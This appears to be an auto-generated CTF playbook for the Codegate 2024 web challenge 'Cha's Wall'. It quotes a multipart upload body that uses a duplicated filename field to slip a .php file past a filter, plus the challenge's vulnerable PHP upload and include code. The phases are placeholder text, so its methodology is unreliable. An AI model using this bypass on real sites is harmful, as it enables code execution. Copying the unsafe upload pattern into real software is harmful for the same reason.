# Cha's Wall&emsp;Web, 250 points

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DE91A04E2D8675A7`
> Repository: pwning/public-writeup
> Original path: codegate2024/web_chas_wall/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2024/web_chas_wall/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Codegate 2024
**Difficulty:** 

## Description

Public codegate 2024 write-up for Cha's Wall&emsp;Web, 250 points.

## Concept

Public codegate 2024 write-up for Cha's Wall&emsp;Web, 250 points.

## Objective

Reproduce the documented solution for Cha's Wall&emsp;Web, 250 points and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
--BOUNDARY
Content-Disposition: form-data; name="file"; filename=foo.php; filename*=UTF-8''foo
Content-Type: text/plain

whatever-data-here
--BOUNDARY--

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
";

    if (is_uploaded_file($_FILES['file']['tmp_name'])) {
        $filename = basename($_FILES['file']['name']);
        if (move_uploaded_file( $_FILES['file']['tmp_name'], "$SANDBOX/" . $filename)) {
            echo "alert('File upload success!');";
        }
    }
    if (isset($_GET['path'])) {
        if (file_exists($_GET['path'])) {
            echo "file exists";
            if ($_SESSION['admin'] == 1 && $_GET['passcode'] === SECRET_CODE) {
                include($_GET['path']);
            }
            echo "";
        } else {
            echo "file doesn't exist";
        }
    }
    if (isset($filename)) {
        unlink("$SANDBOX/" . $filename);
    }
?>

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2024/web_chas_wall/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2024/web_chas_wall/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
